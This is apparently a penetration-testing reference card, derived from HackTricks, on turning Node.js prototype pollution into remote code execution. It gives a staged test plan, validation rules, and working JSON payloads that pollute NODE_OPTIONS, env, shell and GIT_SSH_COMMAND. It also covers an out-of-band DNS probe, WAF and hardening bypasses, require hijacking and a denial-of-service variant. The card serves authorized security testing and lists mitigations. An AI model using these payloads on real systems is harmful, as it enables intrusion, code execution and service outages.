# Node.js Prototype Pollution to RCE

`pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md)

> A server-side prototype pollution primitive in Node.js is escalated to remote code execution by polluting Object.prototype with child_process spawn options (env/NODE_OPTIONS/shell/execArgv) or require metadata, so a later process spawn or require runs attacker-controlled code.

## Fire when you see (fingerprints)
- Node.js backend handling user JSON that is merged/cloned (recursive merge, Object.assign, lodash _.merge, deep extend)
- Code paths using child_process (fork/spawn/exec/execSync/spawnSync/execFile) after processing user input
- Dynamic-key grouping on plain objects: grouped[groupKey] ??= {}; grouped[groupKey][fieldKey]=value with attacker-controlled keys
- require() with a path/package influenced after the pollution point
- Libraries spawning external processes with inherited env: simple-git (GIT_SSH_COMMAND), TypeORM, n8n-style node parameters
- Node >=19 for --import data: URI trick; pre-18.4 for unpatched spawn/spawnSync options pollution


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a Node.js service merging/cloning user JSON · *do:* confirm a live Node backend with a recursive-merge/`Object.assign`/lodash `_.merge` path over user JSON · *expect:* such an endpoint exists · *→* pass: P1 · fail: **primary app is PHP (PP2RCE N/A); Node estate `node.`/`node-staging.` = 000/down, `n8n.` = 525/down AND workflow-exec on IG infra is FORBIDDEN, `rancher2` = 525** → class not present here, stop and file reference-only.
- [P0.2] controlled accounts; proxy on; Collaborator/oastify for DNS OOB.

**P1 · Surface mapping**
- [P1.1] Nuxt news **SSR** endpoints accepting JSON that merge into options/config server-side — the only live Node candidate on this estate.
- [P1.2] Any Node microservice that comes back up (`node.`/`n8n.`): if `n8n` is ever reachable, its PP→`GIT_SSH_COMMAND` (simple-git) gadget is **REFERENCE-ONLY** — workflow execution on IG infra is forbidden.

**P2 · Detection probes** (only if P1 finds a live Node JSON-merge sink)
- [P2.1] *do:* DNS/OOB probe — send the `__proto__.NODE_OPTIONS=--inspect=id.oastify.com` payload (see Payloads) · *expect:* DNS hit at your Collaborator from a spawned process · *→* pass: P3.
- [P2.2] *do:* pollution-reaches-child confirm — pollute `.env`/`.argv0`, then trigger a spawn · *expect:* spawned-process behaviour change or OOB callback · *→* pass: P3.
- [P2.3] *do:* **DoS signal (missing-guard):** one request polluting an inherited key a later read requires · *expect:* a single repeated-throw error (e.g. `EntityPropertyNotFoundError`) trend · *→* pass: P3. **Floor:** controlled target, ONE probe, stop at the error-trend — never loop to actually crash the process.

**P3 · Confirmation**
- [P3.1] *do:* baseline JSON vs one with a `__proto__` (or `constructor.prototype`) key — one changed variable · *expect:* polluted property observable on a fresh object / OOB fires ONLY with the `__proto__` variant · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* PP2RCE via env (fork) — `NODE_OPTIONS=--require /proc/self/environ` + `env.EVIL` execSync marker (see Payloads) · *expect:* benign marker `touch /tmp/pp2rce` / OOB DNS · *→* pass: P4.2. **Floor:** benign marker only, operator-fires, one proof.
- [P4.2] *do:* filesystem-less (Node≥19) — `NODE_OPTIONS=--import data:text/javascript;base64,…` · *expect:* same benign marker in read-only/ESM env · *→* pass: P5.
- [P4.3] *do:* no-spawn target — pollute require metadata (`main`/`exports`, see Payloads) to load a spawn-on-import `.js`, then the env/cmdline trick · *expect:* attacker file executes · *→* ceiling.

**P5 · Escalation & chaining**
- [P5.1] dynamic-key grouping (`groupKey=__proto__`) → `Object.prototype[GIT_SSH_COMMAND]` inherited by a simple-git child env → RCE (n8n GSuiteAdmin chain; pollution persists even if the op later errors). **REFERENCE-ONLY here** (n8n exec forbidden/down) — name as ceiling.
- [P5.2] same primitive without an RCE gadget = process-wide DoS. **Floor: reference-only, do not fire on prod.**

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline JSON + polluted JSON + the single changed key, OOB callback log, before/after spawn behaviour, and video PoC of the benign marker. Run the 8-gate; severity = demonstrated ceiling (pollution-confirmed < OOB < benign-RCE marker), never imagined.

**P7 · Write-back**
- record first-class: "PP2RCE N/A on PHP primary; Node estate down/forbidden → reference-only" or any live Nuxt-SSR result + evidence ref to this card's results and engagement memory; refutation revives if a Node JSON-merge surface appears.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** two stages — (1) **pollution-confirm**: baseline JSON vs one differing only by a `__proto__` (or `constructor.prototype`) key makes a polluted property observable on a **fresh object** (`({}).<key>` returns the value) — the PP primitive, gadget-independent; (2) **RCE-confirm**: a **unique-token OOB callback** from the spawned child (`NODE_OPTIONS=--inspect=<uniq>.<oast>` DNS), OR **benign per-OS command output** / one reversible sentinel marker from the env/cmdline/`--import` gadget. The signal fires only with the `__proto__` variant, never the baseline.
- **Success shapes:** env-gadget (`.env`+`NODE_OPTIONS=--require /proc/self/environ`) on fork/exec/execSync/execFileSync (work post-18.4 `kEmptyObject`); spawn/spawnSync only when the app passes an `options` object (e.g. `{cwd:'/tmp'}`); cmdline (`--require /proc/self/cmdline`+`argv0`); filesystem-less `--import data:text/javascript;base64,…` (Node ≥19, ESM/read-only, skips `--require`-only filters); `execArgv` (fork-only); stdin (`shell=/usr/bin/vim`+`input=:!{…}\n`); Windows UNC `\\127.0.0.1\C$\…\calc.exe`; dynamic-key grouping `groupKey=__proto__`→`Object.prototype[GIT_SSH_COMMAND]` via simple-git; require-metadata (`main`/`exports`/`data.name`) forcing a spawn-on-import `.js`. Exec output: Linux `uid=`/`gid=`, Windows `NT AUTHORITY`/calc; `--inspect` domain-hiding `id\"\".oastify\"\".com`. Pollution observed but no spawn/require reached = PP primitive only, not RCE.
- **Benign proof (floor):** OOB DNS first (side-effect-free) for reach; then ONE reversible marker (`touch /tmp/pp2rce_<token>`, removed after) or one read-only command (`id`); operator-fires; no destructive gadget, no persistence. The same-primitive process-wide DoS (`EntityPropertyNotFoundError` trend) is reference-only — observe the trend, never loop to crash the process.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — code execution on the Node host as the app identity. Pollution-confirmed with no spawn/require gadget reached = the PP primitive (band per its own reach; same-primitive DoS = Low); `unreached` for exec until a gadget fires. Authenticated-only input is still Critical impact; the auth precondition is recorded, not discounted.
- **Fallback:** clean deterministic oracle (fresh-object pollution check + OOB / per-OS exec marker).

**Dedup:** per-input · key = each merge/clone/dynamic-key sink reaching `Object.prototype` (host + route-template + the JSON field) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- DNS/OOB probe via NODE_OPTIONS --inspect: {"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=id.oastify.com"}}
- Confirm pollution reaches a child env by polluting .env/.argv0 then observing a spawned process behavior or OOB callback
- Search target for spawn-on-import .js files: find / -name '*.js' -exec grep -l child_process {} \; then grep for top-level exec/spawn/fork calls (not inside require/function)
- DoS signal: polluted inherited key causes repeated EntityPropertyNotFoundError (TypeORM) until process restart


## Exploitation
- PP2RCE via env vars (fork): pollute __proto__.env={EVIL:"...execSync('cmd')...//"} and __proto__.NODE_OPTIONS='--require /proc/self/environ'; normalizeSpawnArguments turns polluted .env into envPairs
- Via cmdline: __proto__.argv0='...execSync()...//' + __proto__.NODE_OPTIONS='--require /proc/self/cmdline'
- Filesystem-less (Node >=19): __proto__.NODE_OPTIONS='--import data:text/javascript;base64,<b64 js>' — no disk write needed, works in ESM-only / read-only envs
- execArgv trick (fork only): __proto__.execPath='/bin/sh', argv0='/bin/sh', execArgv=['-c','touch /tmp/x']
- stdin trick (execSync/execFileSync/spawnSync): __proto__.shell='/usr/bin/vim', input=':!{touch /tmp/x}\n'
- Windows: __proto__.shell='\\\\127.0.0.1\\C$\\Windows\\System32\\calc.exe'
- Dynamic-key grouping -> Git SSH RCE: groupKey='__proto__' makes ??= skip, then Object.prototype[GIT_SSH_COMMAND]=value inherited by simple-git child env (n8n GSuiteAdmin chain); pollution persists even if the operation later errors
- constructor.prototype path as alternative to __proto__ (JSON {"constructor":{"prototype":{...}}})
- VM gadget: pollute contextExtensions of vm library methods (fixed in recent versions)


## Escalation
- No-spawn targets: pollute require metadata to force loading a spawn-on-import .js (e.g. /opt/yarn-*/preinstall.js, npm changelog.js) then env/cmdline trick runs the code
- Absolute require with no main in package.json: pollute __proto__.main='/tmp/malicious.js' so require('bytes') loads attacker file
- Relative require: pollute __proto__.exports={'.':'./malicious.js'} + __proto__['1']='/tmp', or data.exports/path/name variants, to redirect require('./x.js')
- Same primitive without RCE gadget = process-wide DoS (repeated throw until restart)


## Bypasses
- WAF domain-hiding in OOB: NODE_OPTIONS='--inspect=id\"\".oastify\"\".com'
- --import bypasses hardening libs that only filter --require
- kEmptyObject fix (Node >=18.4) breaks spawn/spawnSync options pollution ONLY when no options object is passed — still works if app passes options (e.g. {cwd:'/tmp'}); fork/exec/execSync/execFileSync unaffected
- Node 20+ CopyOptions() blocks nested-option (stdio) pollution but NOT NODE_OPTIONS/--import via env (tracked in Node #50559)


## Payloads
```
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ","env":{"EVIL":"console.log(require('child_process').execSync('touch /tmp/pp2rce').toString())//"}}}
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/cmdline","argv0":"...execSync('cmd')...//"}}
{"__proto__":{"NODE_OPTIONS":"--import data:text/javascript;base64,cmVxdWlyZSgnY2hpbGRfcHJvY2Vzcycp..."}}
{"groupKey":"__proto__","fieldKey":"GIT_SSH_COMMAND","value":"sh -c 'id > /tmp/pp-git' --"}
{"__proto__":{"main":"/tmp/malicious.js"}} then require('bytes')
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=id.oastify.com"}}
```


## Tools
- ysoserial? no — server-side-prototype-pollution gadget collections: yuske/server-side-prototype-pollution, KTH-LangSec/server-side-prototype-pollution
- Burp / oastify (DNS interaction)


## Notes
- Pollution only works when the accessed attribute is undefined — if code sets a value on options first, it cannot be overwritten
- normalizeSpawnArguments includes prototype keys when building envPairs; .env must be polluted (not just any key) for the env var to be FIRST, which is why NODE_OPTIONS is set outside .env
- GIT_SSH_COMMAND is interpreted by Git through the shell when cloning an SSH-style remote — a strong external-process gadget
- Mitigation: Object.create(null) for dict data, validate path components against __proto__/constructor/prototype, iterate own keys only, build child env from explicit own properties


## Related
- nodejs-proto-prototype-pollution (parent)
- Silent Spring paper (arxiv 2207.11171)
- PortSwigger server-side prototype pollution research
